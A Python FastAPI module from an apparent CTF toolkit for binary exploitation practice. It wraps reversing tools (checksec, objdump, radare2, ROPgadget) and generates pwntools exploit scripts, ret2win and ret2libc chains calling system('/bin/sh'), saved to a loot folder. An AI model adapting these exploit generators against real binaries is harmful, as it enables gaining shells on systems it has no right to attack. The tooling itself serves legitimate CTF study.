"""Reverse engineering + aides pwn statiques : checksec, désassemblage,
recherche de gadgets ROP, liste de fonctions (radare2), motif cyclique
De Bruijn pour trouver un offset de débordement sans quitter le navigateur.
"""
from __future__ import annotations

import re

from fastapi import APIRouter, HTTPException
from pydantic import BaseModel

from .. import binary_tools
from .. import challenges_core as core
from ..process_utils import run_cmd, run_cmd_full, tool_available

router = APIRouter(prefix="/api/rev", tags=["rev"])


def _resolve(ctf, cat, chall, relpath):
    try:
        return core.resolve_in_challenge(ctf, cat, chall, "files", relpath)
    except ValueError as e:
        raise HTTPException(400, str(e))


def _find_symbol_address(path, symbol: str) -> int | None:
    """Adresse (ou offset si PIE) d'un symbole via nm — ne fonctionne que si
    le binaire n'est pas stripped."""
    if not tool_available("nm"):
        return None
    r = run_cmd(["nm", str(path)], timeout=20)
    if not r.ok:
        return None
    for line in r.stdout.splitlines():
        parts = line.split()
        if len(parts) >= 3 and parts[-1] == symbol:
            try:
                return int(parts[0], 16)
            except ValueError:
                continue
    return None


# Gadgets ROP classiques utiles pour construire une chaîne d'appel (System V
# x86-64 : rdi, rsi, rdx, rcx, r8, r9) à la main ou pour un ret2libc.
USEFUL_GADGET_PATTERNS = [
    ("pop rdi ; ret", r"^pop rdi ; ret$"),
    ("pop rsi ; ret", r"^pop rsi ; ret$"),
    ("pop rsi ; pop r15 ; ret", r"^pop rsi ; pop r15 ; ret$"),
    ("pop rdx ; ret", r"^pop rdx ; ret$"),
    ("pop rdx ; pop r12 ; ret", r"^pop rdx ; pop r12 ; ret$"),
    ("pop rax ; ret", r"^pop rax ; ret$"),
    ("pop rcx ; ret", r"^pop rcx ; ret$"),
    ("syscall", r"^syscall$"),
    ("leave ; ret", r"^leave ; ret$"),
    ("ret", r"^ret$"),
]


@router.post("/{ctf}/{cat}/{chall}/checksec")
def checksec(ctf: str, cat: str, chall: str, relpath: str):
    src = _resolve(ctf, cat, chall, relpath)
    if tool_available("checksec"):
        r = run_cmd(["checksec", "--no-banner", "--no-warnings", "--output", "json", "file", str(src)], timeout=15)
        parsed = _parse_checksec_json(r.stdout)
        if parsed:
            return parsed
        # checksec 2.x (script bash, celui d'apt sur Debian/Ubuntu) : autre
        # syntaxe (--file=) et autre JSON
        r = run_cmd(["checksec", "--output=json", f"--file={src}"], timeout=15)
        parsed = _parse_checksec_json(r.stdout)
        if parsed:
            return parsed
        # format JSON non reconnu (autre version de checksec) -- on retombe
        # sur la table brute plutôt que de ne rien renvoyer
        r = run_cmd(["checksec", "--no-banner", "--no-warnings", "file", str(src)], timeout=15)
        if not r.stdout.strip():
            r = run_cmd(["checksec", f"--file={src}"], timeout=15)
        return {"tool": "checksec", "stdout": r.stdout}
    r = run_cmd(["file", "-b", str(src)], timeout=10)
    return {"tool": "file", "stdout": r.stdout, "hint": "installe checksec (AUR) pour NX/PIE/canary/RELRO"}


def _parse_checksec_json(raw: str) -> dict | None:
    """Ne garde que les 4 protections qui changent vraiment la stratégie
    d'exploit (RELRO/Canary/NX/PIE) -- le format table de checksec mélange
    ~18 colonnes (FORTIFY, SafeStack, Selfrando...) qui n'intéressent
    presque jamais un challenge CTF classique, et le dump brut en <pre>
    rend les colonnes illisibles une fois retourné à la ligne."""
    import json as _json
    try:
        data = _json.loads(raw)
    except Exception:
        return None
    if isinstance(data, list):
        try:
            checks = data[0]["checks"]
        except Exception:
            return None
    elif isinstance(data, dict) and data:
        # checksec 2.x : {"/chemin": {"relro": "full", "canary": "yes", "nx": "yes", "pie": "no", ...}}
        v = next(iter(data.values()))
        if not isinstance(v, dict) or "nx" not in v:
            return None
        yes = lambda k: str(v.get(k, "")).lower() in ("yes", "enabled", "true")
        checks = {
            "relro": {"value": {"full": "Full RELRO", "partial": "Partial RELRO"}.get(str(v.get("relro", "")).lower(), "No RELRO")},
            "canary": {"value": "Canary found" if yes("canary") else "No canary found"},
            "nx": {"value": "NX enabled" if yes("nx") else "NX disabled"},
            "pie": {"value": "PIE enabled" if yes("pie") else "PIE disabled"},
        }
    else:
        return None

    def get(key):
        c = checks.get(key, {})
        return c.get("value", "inconnu")

    relro, canary, nx, pie = get("relro"), get("canary"), get("nx"), get("pie")
    no_canary = "no canary" in canary.lower()
    no_pie = "disabled" in pie.lower()
    nx_on = "enabled" in nx.lower()

    if no_canary and no_pie:
        verdict = ("Pas de canary et pas de PIE : débordement de pile classique, adresses "
                   "fixes d'une exécution à l'autre. Utilise Motif cyclique pour l'offset, "
                   "puis Chaîne ret2win (si une fonction affiche le flag) ou ret2libc.")
    elif no_canary and not no_pie:
        verdict = ("Pas de canary mais PIE actif : débordement de pile possible, mais il "
                   "faudra d'abord une adresse fuitée pour contourner le PIE (calculer la "
                   "base avant de construire la chaîne).")
    elif not no_canary:
        verdict = ("Canary présent : un débordement de pile classique plantera avant "
                   "d'atteindre l'adresse de retour, sauf à fuiter le canary d'abord.")
    else:
        verdict = "Vérifie la combinaison RELRO/Canary/NX/PIE ci-dessus pour choisir la stratégie."
    if not nx_on:
        verdict += " NX désactivé : shellcode sur la pile envisageable, pas besoin de ROP."

    return {
        "verdict": verdict,
        "relro": relro, "canary": canary, "nx": nx, "pie": pie,
    }


@router.post("/{ctf}/{cat}/{chall}/strings")
def strings(ctf: str, cat: str, chall: str, relpath: str, min_len: int = 8):
    src = _resolve(ctf, cat, chall, relpath)
    r = run_cmd(["strings", "-n", str(min_len), str(src)], timeout=30)
    lines = r.stdout.splitlines()
    import re
    flags = re.findall(r"[A-Za-z0-9_]{2,15}\{[^{}\r\n]{2,120}\}", r.stdout)
    return {"count": len(lines), "lines": lines[:2000], "flag_candidates": list(dict.fromkeys(flags))}


@router.post("/{ctf}/{cat}/{chall}/disasm")
def disasm(ctf: str, cat: str, chall: str, relpath: str, target: str = "main", intel: bool = True):
    """objdump -d, filtré autour d'une fonction (par défaut main)."""
    src = _resolve(ctf, cat, chall, relpath)
    if not tool_available("objdump"):
        raise HTTPException(409, "objdump non installé")
    cmd = ["objdump", "-d"]
    if intel:
        cmd += ["-M", "intel"]
    cmd.append(str(src))
    r = run_cmd(cmd, timeout=30)
    if not r.ok:
        return {"stdout": "", "stderr": r.stderr}
    lines = r.stdout.splitlines()
    if target:
        out, capture = [], False
        for line in lines:
            if f"<{target}>:" in line:
                capture = True
            elif capture and line.strip() == "":
                if out:
                    break
            if capture:
                out.append(line)
        if out:
            return {"stdout": "\n".join(out[:400]), "symbol": target}
    return {"stdout": "\n".join(lines[:400]), "symbol": None}


@router.post("/{ctf}/{cat}/{chall}/functions")
def functions(ctf: str, cat: str, chall: str, relpath: str):
    """Liste des fonctions détectées par radare2 (aaa puis aflj)."""
    src = _resolve(ctf, cat, chall, relpath)
    if not tool_available("r2") and not tool_available("radare2"):
        raise HTTPException(409, "radare2 non installé")
    binary = "radare2" if tool_available("radare2") else "r2"
    r = run_cmd([binary, "-q", "-e", "scr.color=0", "-c", "aaa; aflj", str(src)], timeout=60)
    if not r.ok:
        return {"stdout": r.stdout, "stderr": r.stderr, "functions": []}
    import json
    try:
        funcs = json.loads(r.stdout)
        funcs = [{"name": f.get("name"), "offset": hex(f.get("offset", 0)), "size": f.get("size")} for f in funcs]
    except Exception:
        funcs = []
    return {"functions": funcs}


@router.post("/{ctf}/{cat}/{chall}/ropgadget")
def ropgadget(ctf: str, cat: str, chall: str, relpath: str, grep: str | None = None):
    src = _resolve(ctf, cat, chall, relpath)
    if not tool_available("ROPgadget"):
        raise HTTPException(409, "ROPgadget non installé")
    cmd = ["ROPgadget", "--binary", str(src)]
    r = run_cmd(cmd, timeout=60)
    out = r.stdout
    if grep:
        out = "\n".join(l for l in out.splitlines() if grep.lower() in l.lower())
    return {"stdout": out[:60_000]}


@router.post("/{ctf}/{cat}/{chall}/one-gadget")
def one_gadget(ctf: str, cat: str, chall: str, relpath: str):
    src = _resolve(ctf, cat, chall, relpath)
    if not tool_available("one_gadget"):
        raise HTTPException(409, "one_gadget non installé (gem install one_gadget)")
    r = run_cmd(["one_gadget", str(src)], timeout=60)
    if not r.stdout.strip():
        # one_gadget échoue "en silence" (code de sortie 1, rien sur stdout
        # ni stderr) sur une glibc trop récente pour sa base de signatures --
        # sans ce message l'utilisateur voit juste un résultat vide, sans
        # savoir si l'outil a buggé ou s'il n'y a vraiment rien à trouver
        # (le frontend affiche stdout tel quel, donc le message doit y être).
        return {"stdout": "one_gadget n'a rien trouvé (sortie vide) -- probable incompatibilité "
                "avec cette version de glibc, trop récente pour sa base de signatures. Pas "
                "bloquant : construis la chaîne à la main avec les gadgets ci-dessus "
                "(pop rdi, etc.) et ropchain-ret2libc."}
    return {"stdout": r.stdout}


# ── Motif cyclique (offset de débordement) — pur Python, sans pwntools ──
class CyclicBody(BaseModel):
    length: int = 200


@router.post("/cyclic")
def cyclic(body: CyclicBody):
    if body.length < 1 or body.length > 1_000_000:
        raise HTTPException(400, "longueur invalide")
    pattern = binary_tools.cyclic(body.length)
    return {"pattern": pattern, "hex": pattern.encode().hex()}


@router.post("/{ctf}/{cat}/{chall}/useful-gadgets")
def useful_gadgets(ctf: str, cat: str, chall: str, relpath: str):
    """Repère dans la sortie ROPgadget les gadgets classiques (pop reg ; ret,
    syscall...) nécessaires pour monter une chaîne ret2libc/ret2syscall à la
    main — plus rapide que de grep soi-même des milliers de lignes."""
    src = _resolve(ctf, cat, chall, relpath)
    if not tool_available("ROPgadget"):
        raise HTTPException(409, "ROPgadget non installé")
    r = run_cmd(["ROPgadget", "--binary", str(src)], timeout=60)
    if not r.ok:
        raise HTTPException(400, r.stderr or "ROPgadget a échoué")
    found: dict[str, str] = {}
    for line in r.stdout.splitlines():
        if " : " not in line:
            continue
        addr, instr = line.split(" : ", 1)
        instr = instr.strip()
        for label, pattern in USEFUL_GADGET_PATTERNS:
            if label not in found and re.match(pattern, instr):
                found[label] = addr.strip()
    missing = [label for label, _ in USEFUL_GADGET_PATTERNS if label not in found]
    return {"found": found, "missing": missing}


class Ret2winBody(BaseModel):
    offset: int
    win_symbol: str = "win"
    pie: bool = False


@router.post("/{ctf}/{cat}/{chall}/ropchain-ret2win")
def ropchain_ret2win(ctf: str, cat: str, chall: str, relpath: str, body: Ret2winBody):
    """Génère un solve.py de chaîne ret2win : trouve l'adresse du symbole
    cible (ex: `win`) via nm, construit le payload `b"A"*offset + p64(addr)`,
    et l'enregistre dans loot/ (ne touche jamais au solve.py existant)."""
    src = _resolve(ctf, cat, chall, relpath)
    addr = _find_symbol_address(src, body.win_symbol)
    if addr is None:
        raise HTTPException(
            404,
            f"symbole '{body.win_symbol}' introuvable (binaire stripped ?) — "
            "cherche l'adresse à la main avec objdump/radare2 (onglet fonctions) "
            "et construis le payload toi-même : b'A'*offset + p64(adresse)",
        )
    pie_note = (
        "\n# PIE actif : WIN est un OFFSET depuis la base du binaire, pas une "
        "adresse absolue -- il faut d'abord fuiter/connaître la base (ex: via "
        "une adresse de retour divulguée) et l'ajouter à exe.address.\n"
        if body.pie else ""
    )
    win_expr = f"{hex(addr)} + exe.address" if body.pie else hex(addr)
    snippet = f'''#!/usr/bin/env python3
# Chaine ret2win generee par CTF Toolkit -- offset={body.offset}, cible={body.win_symbol}@{hex(addr)}
from pwn import *

exe = ELF('./files/{src.name}')
context.binary = exe
OFFSET = {body.offset}
{pie_note}WIN = {win_expr}

payload = b"A" * OFFSET + p64(WIN)

io = exe.process()
io.sendline(payload)
io.interactive()
'''
    loot = core.challenge_dir(ctf, cat, chall) / "loot"
    loot.mkdir(exist_ok=True)
    out_path = loot / f"ropchain_ret2win_{body.win_symbol}.py"
    out_path.write_text(snippet, encoding="utf-8")
    return {"win_address": hex(addr), "snippet": snippet, "saved_to": f"loot/{out_path.name}"}


def _find_dynsym_address(path, symbol: str) -> int | None:
    """Adresse d'un symbole dans la table de symboles DYNAMIQUE (`nm -D`) --
    contrairement à la table normale, elle n'est jamais strippée sur une
    libc partagée, donc ça marche même sur la libc système."""
    if not tool_available("nm"):
        return None
    r = run_cmd_full(["nm", "-D", str(path)], timeout=20)
    if not r.ok:
        return None
    for line in r.stdout.splitlines():
        parts = line.split()
        if len(parts) < 3 or not parts[0]:
            continue
        # nm -D affiche souvent "system@@GLIBC_2.2.5" -> on compare le nom
        # sans le suffixe de version.
        name = parts[-1].split("@@")[0].split("@")[0]
        if name == symbol:
            try:
                return int(parts[0], 16)
            except ValueError:
                continue
    return None


def _find_string_offset(path, target: str) -> int | None:
    """Offset de la première occurrence EXACTE d'une chaîne (ex: "/bin/sh")
    via `strings -a -t x` (adresse en hexa de chaque chaîne trouvée)."""
    r = run_cmd_full(["strings", "-a", "-t", "x", str(path)], timeout=30)
    if not r.ok:
        return None
    for line in r.stdout.splitlines():
        parts = line.split(None, 1)
        if len(parts) == 2 and parts[1] == target:
            try:
                return int(parts[0], 16)
            except ValueError:
                continue
    return None


class LibcBaseFromLeakBody(BaseModel):
    leaked_addr: str
    symbol: str  # ex: "puts", "system", "printf" -- la fonction dont l'adresse a fuité
    libc_relpath: str


@router.post("/{ctf}/{cat}/{chall}/libc-base-from-leak")
def libc_base_from_leak(ctf: str, cat: str, chall: str, body: LibcBaseFromLeakBody):
    """Calcule la base réelle de la libc à partir d'une adresse fuitée (ex: via
    puts(puts@got) qui affiche l'adresse réelle de puts en mémoire) : base =
    fuite - offset_du_symbole_dans_le_fichier_libc. À réutiliser comme
    libc_base dans /ropchain-ret2libc. C'est l'étape qui manque quand la libc
    est PIE (le cas quasi systématique aujourd'hui) -- sans elle, libc_base=0
    pointe dans le vide et la chaîne segfault."""
    libc = _resolve(ctf, cat, chall, body.libc_relpath)
    if not libc.exists():
        raise HTTPException(404, "libc introuvable dans files/")
    offset = _find_dynsym_address(libc, body.symbol)
    if offset is None:
        raise HTTPException(404, f"symbole '{body.symbol}' introuvable dans cette libc")
    leaked = int(body.leaked_addr, 16) if body.leaked_addr.lower().startswith("0x") else int(body.leaked_addr)
    base = leaked - offset
    if base <= 0 or base % 0x1000 != 0:
        return {
            "base": hex(base), "warning":
            "la base ne tombe pas sur une page (multiple de 0x1000) -- vérifie "
            "que l'adresse fuitée correspond bien à ce symbole précis",
        }
    return {"base": hex(base)}


class Ret2libcBody(BaseModel):
    offset: int
    libc_relpath: str
    libc_base: str = "0"  # "0" seulement si la libc fournie N'EST PAS PIE (rare) --
    # sinon calcule-la d'abord avec /libc-base-from-leak à partir d'une fuite
    binary_has_pop_rdi: bool = True  # sinon, cherche le gadget dans la libc


@router.post("/{ctf}/{cat}/{chall}/ropchain-ret2libc")
def ropchain_ret2libc(ctf: str, cat: str, chall: str, relpath: str, body: Ret2libcBody):
    """Chaîne ret2libc classique : pop rdi ; ret -> "/bin/sh" -> ret (align.
    pile) -> system(). Cherche automatiquement system() et "/bin/sh" dans la
    libc fournie (fichier du challenge), et le gadget pop rdi dans le
    binaire (ou la libc si absent du binaire). Fonctionne tel quel sans
    ASLR ; avec ASLR, passe `libc_base` (adresse fuitée au préalable)."""
    src = _resolve(ctf, cat, chall, relpath)
    libc = _resolve(ctf, cat, chall, body.libc_relpath)
    if not libc.exists():
        raise HTTPException(404, "libc introuvable dans files/")
    if not tool_available("ROPgadget"):
        raise HTTPException(409, "ROPgadget non installé")

    system_off = _find_dynsym_address(libc, "system")
    binsh_off = _find_string_offset(libc, "/bin/sh")
    if system_off is None or binsh_off is None:
        raise HTTPException(404, "system() ou \"/bin/sh\" introuvable dans cette libc")

    gadget_source = src if body.binary_has_pop_rdi else libc
    r = run_cmd_full(["ROPgadget", "--binary", str(gadget_source)], timeout=90)
    pop_rdi = ret_only = None
    for line in r.stdout.splitlines():
        if " : " not in line:
            continue
        addr, instr = line.split(" : ", 1)
        instr = instr.strip()
        if pop_rdi is None and instr == "pop rdi ; ret":
            pop_rdi = int(addr.strip(), 16)
        if ret_only is None and instr == "ret":
            ret_only = int(addr.strip(), 16)
    if pop_rdi is None:
        raise HTTPException(
            404,
            "gadget 'pop rdi ; ret' introuvable dans "
            f"{'le binaire' if body.binary_has_pop_rdi else 'la libc'} — "
            "réessaie avec binary_has_pop_rdi inversé, ou cherche-le toi-même",
        )

    base = int(body.libc_base, 16) if body.libc_base.lower().startswith("0x") else int(body.libc_base)
    pop_rdi_abs = pop_rdi if body.binary_has_pop_rdi else pop_rdi + base
    system_abs = system_off + base
    binsh_abs = binsh_off + base
    ret_abs = (ret_only + base) if (ret_only and not body.binary_has_pop_rdi) else ret_only

    pie_note = (
        "# libc_base=0 -> fonctionne seulement si l'ASLR est désactivée ou si tu as\n"
        "# déjà la base réelle. Sinon : fuite d'abord une adresse libc (ex: via puts\n"
        "# sur son propre GOT), calcule base = fuite - offset_connu, relance avec\n"
        "# libc_base=<base>.\n" if base == 0 else ""
    )
    ret_line = f"RET_ALIGN = {hex(ret_abs)}  # gadget 'ret' seul, pour l'alignement pile (glibc récente, movaps)\n" if ret_abs else ""
    ret_in_chain = "p64(RET_ALIGN) + " if ret_abs else ""
    snippet = f'''#!/usr/bin/env python3
# Chaine ret2libc generee par CTF Toolkit
from pwn import *

exe = ELF('./files/{src.name}')
libc = ELF('./files/{libc.name}')
context.binary = exe

OFFSET = {body.offset}
POP_RDI = {hex(pop_rdi_abs)}
BINSH   = {hex(binsh_abs)}
SYSTEM  = {hex(system_abs)}
{ret_line}{pie_note}
payload = b"A" * OFFSET
payload += p64(POP_RDI) + p64(BINSH)
payload += {ret_in_chain}p64(SYSTEM)

io = exe.process()
io.sendline(payload)
io.interactive()
'''
    loot = core.challenge_dir(ctf, cat, chall) / "loot"
    loot.mkdir(exist_ok=True)
    out_path = loot / "ropchain_ret2libc.py"
    out_path.write_text(snippet, encoding="utf-8")
    return {
        "pop_rdi": hex(pop_rdi_abs), "system": hex(system_abs), "binsh": hex(binsh_abs),
        "ret_align": hex(ret_abs) if ret_abs else None,
        "snippet": snippet, "saved_to": f"loot/{out_path.name}",
    }


class CyclicFindBody(BaseModel):
    value: str  # 4+ caractères ASCII, ou hex (ex: 61616161), ou little-endian hex d'une adresse


@router.post("/cyclic-find")
def cyclic_find(body: CyclicFindBody):
    v = body.value.strip()
    candidate = v
    # valeur hexadécimale (ex: 0x6161616a ou 6161616a) -> on la lit en little-endian
    import re
    if re.fullmatch(r"(0x)?[0-9a-fA-F]{8}", v):
        hexval = v[2:] if v.lower().startswith("0x") else v
        try:
            raw = bytes.fromhex(hexval)[::-1]  # little-endian
            candidate = raw.decode("latin1")
        except Exception:
            pass
    offset = binary_tools.cyclic_find(candidate)
    return {"offset": offset, "interpreted_as": candidate}


class NumBody(BaseModel):
    value: str


@router.post("/int-convert")
def int_convert(body: NumBody):
    """int <-> hex <-> octets (petit et gros boutiste) <-> binaire. Accepte
    0x.., 0b.., décimal ou des octets hex. Pour fabriquer un payload ou lire
    une adresse en un coup."""
    v = body.value.strip()
    n = None
    try:
        if v.lower().startswith("0x"):
            n = int(v, 16)
        elif v.lower().startswith("0b"):
            n = int(v, 2)
        elif v.lstrip("-").isdigit():
            n = int(v, 10)
        else:
            n = int(v, 16)  # suite hex nue
    except ValueError:
        return {"erreur": f"« {v} » n'est pas un nombre reconnu (déc, 0x.., 0b.. ou hex)."}
    nbytes = max(1, (n.bit_length() + 7) // 8)
    be = n.to_bytes(nbytes, "big")
    le = n.to_bytes(nbytes, "little")

    def _printable(b: bytes) -> str:
        return "".join(chr(x) if 32 <= x <= 126 else "." for x in b)

    return {
        "decimal": n,
        "hex": hex(n),
        "binaire": bin(n),
        "octal": oct(n),
        "octets_big_endian": be.hex(" "),
        "octets_little_endian": le.hex(" "),
        "ascii_big_endian": _printable(be),
        "ascii_little_endian": _printable(le),
        "pack_python": f"p64({hex(n)})  # ou struct.pack('<Q', {n})",
    }
